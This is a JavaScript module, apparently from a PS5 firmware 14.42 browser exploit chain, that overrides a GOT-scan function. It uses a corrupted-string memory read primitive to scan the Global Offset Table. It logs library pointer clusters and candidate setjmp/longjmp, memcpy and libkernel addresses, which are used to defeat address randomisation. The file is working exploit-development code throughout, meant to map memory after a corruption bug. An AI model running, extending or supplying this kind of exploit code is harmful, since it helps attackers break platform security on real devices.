// Probe v6 GOT-scan override for PS5 14.42.
//
// Loaded by src/main.js right after src/measure/fontseg-1442.js. A later
// classic script replaces the global fr_scan_got() function, so this file
// runs in place of the v5 scan without changing fontseg-1442.js.
//
// Changes over v5:
//   - log all value clusters (up to 24, v5 logged 12)
//   - MEASURE-GOT-EXTREST*: real external entries outside GOT+0x0..0x6000
//     plus a summary of the 0x8000000xx noise entries
//   - MEASURE-GOT-PAIR50-*: 0x50-apart value pairs over ALL external
//     entries (up to 64 slot pairs, 4 per line)
//   - MEASURE-GOT-LJ: slots that hold lj-0x50 and lj+0x50
// It uses the constants and helpers from global script scope and needs no
// extra P45 cycles.
function fr_scan_got() {
  const vt = fr_vt_num();
  const winStart = vt + GOT_WIN_BACK;
  const chunk = Math.min(TEXT_SCAN_CHUNK, Number(fr_corrupted.length) || TEXT_SCAN_CHUNK);
  const chunks = Math.ceil(GOT_WIN_LEN / chunk);
  const ext = [];
  const wantMap = new Map();
  const gotQ = {};
  for (let k = 0; k < GOT_QWORDS.length; k++) {
    wantMap.set(GOT_BASE_DELTA + GOT_QWORDS[k][1], GOT_QWORDS[k][0]);
  }
  let moduleCount = 0;
  let nonzero = 0;
  let total = 0;
  let bestCluster = null;
  for (let ci = 0; ci < chunks; ci++) {
    const off = ci * chunk;
    const len = Math.min(chunk, GOT_WIN_LEN - off);
    if (fr_stage + 3 + 4 > FR_MAX_CYCLES) {
      fr_log('MEASURE-GOT-SKIP', 'cycleBudget|stage=' + fr_stage + '|idx=' + ci + '/' + chunks + '|max=' + FR_MAX_CYCLES);
      break;
    }
    fr_sync_redirect(winStart + off, 'GOT-WIN-' + ci);
    for (let j = 0; j + 8 <= len; j += 8) {
      const v =
        (fr_corrupted.charCodeAt(j) & 255) |
        ((fr_corrupted.charCodeAt(j + 1) & 255) << 8) |
        ((fr_corrupted.charCodeAt(j + 2) & 255) << 16) |
        ((fr_corrupted.charCodeAt(j + 3) & 255) << 24);
      const hi =
        (fr_corrupted.charCodeAt(j + 4) & 255) |
        ((fr_corrupted.charCodeAt(j + 5) & 255) << 8) |
        ((fr_corrupted.charCodeAt(j + 6) & 255) << 16) |
        ((fr_corrupted.charCodeAt(j + 7) & 255) << 24);
      const value = (hi >>> 0) * 4294967296 + (v >>> 0);
      const wantName = wantMap.get(GOT_WIN_BACK + off + j);
      if (wantName) gotQ[wantName] = value;
      if (value === 0) continue;
      nonzero++;
      if (fr_is_module_like(value)) {
        moduleCount++;
        continue;
      }
      if (fr_is_lib_ptr(value)) {
        ext.push({ slot: GOT_WIN_BACK + off + j, value: value });
      }
    }
    fr_log(
      'MEASURE-GOT-CHUNK',
      'idx=' + ci + '/' + chunks +
        '|slotDelta=0x' + (GOT_WIN_BACK + off).toString(16) +
        '|len=0x' + len.toString(16) +
        '|cycles=' + fr_stage,
    );
  }
  total = ext.length;
  fr_log(
    'MEASURE-GOT-WIN',
    'vt=' + hex64(vt) +
      '|winDelta=0x' + GOT_WIN_BACK.toString(16) +
      '|len=0x' + GOT_WIN_LEN.toString(16) +
      '|chunk=0x' + chunk.toString(16) +
      '|chunks=' + chunks +
      '|nonzero=' + nonzero +
      '|moduleLike=' + moduleCount +
      '|ext=' + total +
      '|cycles=' + fr_stage,
  );
  const sorted = ext.slice().sort((a, b) => a.value - b.value);
  const clusters = [];
  let cur = null;
  for (let i = 0; i < sorted.length; i++) {
    const e = sorted[i];
    if (!cur || e.value - cur.max > 0x40000) {
      cur = { entries: [], min: e.value, max: e.value };
      clusters.push(cur);
    }
    cur.entries.push(e);
    if (e.value > cur.max) cur.max = e.value;
  }
  for (let i = 0; i < clusters.length && i < 24; i++) {
    const c = clusters[i];
    const first = c.entries[0];
    const last = c.entries[c.entries.length - 1];
    fr_log(
      'MEASURE-GOT-CL-' + i,
      'n=' + c.entries.length +
        '|span=0x' + (c.max - c.min).toString(16) +
        '|min=' + hex64(c.min) +
        '|max=' + hex64(c.max) +
        '|slotMinDelta=0x' + first.slot.toString(16) +
        '|slotMaxDelta=0x' + last.slot.toString(16),
    );
    if (!bestCluster || Math.abs(c.entries.length - 31) < Math.abs(bestCluster.entries.length - 31)) bestCluster = c;
  }
  // Dump external entries (slot delta from VT @ absolute pointer) for
  // offline setjmp/longjmp/libkernel-cluster identification.
  for (let i = 0; i < ext.length && i < 256; i += 8) {
    fr_log(
      'MEASURE-GOT-EXT-' + i,
      ext
        .slice(i, i + 8)
        .map((e) => '0x' + e.slot.toString(16) + '@' + hex64(e.value))
        .join(','),
    );
  }
  // External entries outside the GOT dump window (slot delta below
  // 0x1d0000 or at/above 0x1d6000): list the real ones and summarize the
  // 0x8000000xx noise cluster.
  const extRestReal = [];
  let restNoise = 0;
  let restNoiseMin = 0;
  let restNoiseMax = 0;
  let restNoiseSlotMin = null;
  let restNoiseSlotMax = null;
  for (let i = 0; i < ext.length; i++) {
    const e = ext[i];
    if (e.slot >= GOT_BASE_DELTA && e.slot < GOT_DUMP_END) continue;
    if (e.value >= 0x800000200) {
      extRestReal.push(e);
    } else {
      restNoise++;
      if (!restNoiseMin || e.value < restNoiseMin) restNoiseMin = e.value;
      if (e.value > restNoiseMax) restNoiseMax = e.value;
      if (restNoiseSlotMin === null || e.slot < restNoiseSlotMin) restNoiseSlotMin = e.slot;
      if (restNoiseSlotMax === null || e.slot > restNoiseSlotMax) restNoiseSlotMax = e.slot;
    }
  }
  fr_log(
    'MEASURE-GOT-EXTREST',
    'real=' + extRestReal.length +
      '|noise=' + restNoise +
      '|noiseMin=' + hex64(restNoiseMin) +
      '|noiseMax=' + hex64(restNoiseMax) +
      '|noiseSlotMin=' + offhex(restNoiseSlotMin === null ? 0 : restNoiseSlotMin - GOT_BASE_DELTA) +
      '|noiseSlotMax=' + offhex(restNoiseSlotMax === null ? 0 : restNoiseSlotMax - GOT_BASE_DELTA),
  );
  for (let i = 0; i < extRestReal.length && i < 64; i += 8) {
    fr_log(
      'MEASURE-GOT-EXTREST-' + i,
      extRestReal
        .slice(i, i + 8)
        .map((e) => offhex(e.slot - GOT_BASE_DELTA) + '@' + hex64(e.value))
        .join(','),
    );
  }
  if (bestCluster) {
    fr_log(
      'MEASURE-GOT-BEST',
      'n=' + bestCluster.entries.length +
        '|span=0x' + (bestCluster.max - bestCluster.min).toString(16) +
        '|first=' + hex64(bestCluster.entries[0].value) +
        '|firstSlotDelta=0x' + bestCluster.entries[0].slot.toString(16) +
        '|last=' + hex64(bestCluster.entries[bestCluster.entries.length - 1].value),
    );
    for (let i = 0; i < bestCluster.entries.length && i < 36; i += 6) {
      fr_log(
        'MEASURE-LK-CL-' + (i / 6),
        bestCluster.entries
          .slice(i, i + 6)
          .map((e) => '0x' + e.slot.toString(16) + '@' + hex64(e.value))
          .join(','),
      );
    }
  }
  const q = (name) => hex64(gotQ[name] || 0);
  const qoff = (off) => '0x' + (GOT_BASE_DELTA + off).toString(16);
  fr_log('MEASURE-GOT-Q-LOW', 's12=' + qoff(0x60) + '@' + q('s12') + '|s14=' + qoff(0x70) + '@' + q('s14') + '|s16=' + qoff(0x80) + '@' + q('s16') + '|s20=' + qoff(0xa0) + '@' + q('s20'));
  fr_log('MEASURE-GOT-Q-MID', 's336=' + qoff(0xa80) + '@' + q('s336') + '|s392=' + qoff(0xc40) + '@' + q('s392') + '|lj=' + qoff(0x2828) + '@' + q('lj') + '|errno=' + qoff(0x2950) + '@' + q('errno'));
  fr_log('MEASURE-GOT-Q-HI', 'strerror=' + qoff(0x2970) + '@' + q('strerror') + '|sj=' + qoff(0x3e38) + '@' + q('sj') + '|req=' + qoff(0x46f8) + '@' + q('req') + '|memcpy=' + qoff(0x4fd0) + '@' + q('memcpy') + '|ljMinusSj=' + offhex((gotQ.lj || 0) - (gotQ.sj || 0)));
  const ljVal = gotQ.lj || 0;
  const ljSlots = (target) => {
    const out = [];
    for (let i = 0; i < sorted.length && out.length < 16; i++) {
      if (sorted[i].value === target) out.push(offhex(sorted[i].slot - GOT_BASE_DELTA));
    }
    return out.length ? out.join(',') : 'none';
  };
  fr_log(
    'MEASURE-GOT-LJ',
    'lj=' + hex64(ljVal) +
      '|ljMinus50Slot=' + (ljVal > 0x50 ? ljSlots(ljVal - 0x50) : 'none') +
      '|ljPlus50Slot=' + ljSlots(ljVal + 0x50),
  );
  fr_log('MEASURE-GOT-BASE', 'delta=0x' + GOT_BASE_DELTA.toString(16) + '|vtRvaHyp=0x71a0de8|gotRvaHyp=0x' + (0x71a0de8 + GOT_BASE_DELTA).toString(16));
  // Dump external pointers in the GOT range (GOT+0x0..0x6000) as
  // gotOffset@value so setjmp/longjmp and other imports can be identified.
  const gotExt = [];
  for (let i = 0; i < ext.length; i++) {
    if (ext[i].slot >= GOT_BASE_DELTA && ext[i].slot < GOT_DUMP_END) gotExt.push(ext[i]);
  }
  fr_log('MEASURE-GOT-DUMP-COUNT', String(gotExt.length));
  for (let i = 0; i < gotExt.length; i += 5) {
    fr_log(
      'MEASURE-GOT-DUMP-' + (i / 5),
      gotExt
        .slice(i, i + 5)
        .map((e) => '0x' + (e.slot - GOT_BASE_DELTA).toString(16) + '@' + hex64(e.value))
        .join(','),
    );
  }
  // Candidate setjmp/longjmp pairs across ALL external entries (not only
  // the dump window): values 0x50 apart. Slot order is not assumed; the
  // 14.20 slots (0x2828, 0x3e38) differ.
  const gotSorted = gotExt
    .filter((e) => e.value >= 0x800000200)
    .slice()
    .sort((a, b) => a.value - b.value);
  const extReal = sorted.filter((e) => e.value >= 0x800000200);
  const pair50 = [];
  let pair50Count = 0;
  for (let i = 0; i < extReal.length; i++) {
    for (let j = i + 1; j < extReal.length; j++) {
      const dv = extReal[j].value - extReal[i].value;
      if (dv > 0x50) break;
      if (dv !== 0x50) continue;
      pair50Count++;
      if (pair50.length < 64) {
        pair50.push(
          offhex(extReal[i].slot - GOT_BASE_DELTA) + '@' + hex64(extReal[i].value) +
          '~' + offhex(extReal[j].slot - GOT_BASE_DELTA) + '@' + hex64(extReal[j].value) +
          '|dv=' + offhex(dv),
        );
      }
    }
  }
  const pairHits = [];
  for (let i = 0; i < gotSorted.length; i++) {
    for (let j = i + 1; j < gotSorted.length; j++) {
      const dv = gotSorted[j].value - gotSorted[i].value;
      if (dv > 0x80) break;
      const text =
        '0x' + (gotSorted[i].slot - GOT_BASE_DELTA).toString(16) + '@' + hex64(gotSorted[i].value) +
        '~0x' + (gotSorted[j].slot - GOT_BASE_DELTA).toString(16) + '@' + hex64(gotSorted[j].value) +
        '|dv=' + offhex(dv);
      if (pairHits.length < 24) pairHits.push(text);
    }
  }
  fr_log('MEASURE-GOT-PAIR50-COUNT', String(pair50Count));
  for (let i = 0; i < pair50.length && i < 64; i += 4) {
    fr_log('MEASURE-GOT-PAIR50-' + (i / 4), pair50.slice(i, i + 4).join(' | '));
  }
  fr_log('MEASURE-GOT-PAIR-COUNT', String(pairHits.length));
  for (let i = 0; i < pairHits.length && i < 12; i += 3) {
    fr_log('MEASURE-GOT-PAIR-' + (i / 3), pairHits.slice(i, i + 3).join(' | '));
  }
}
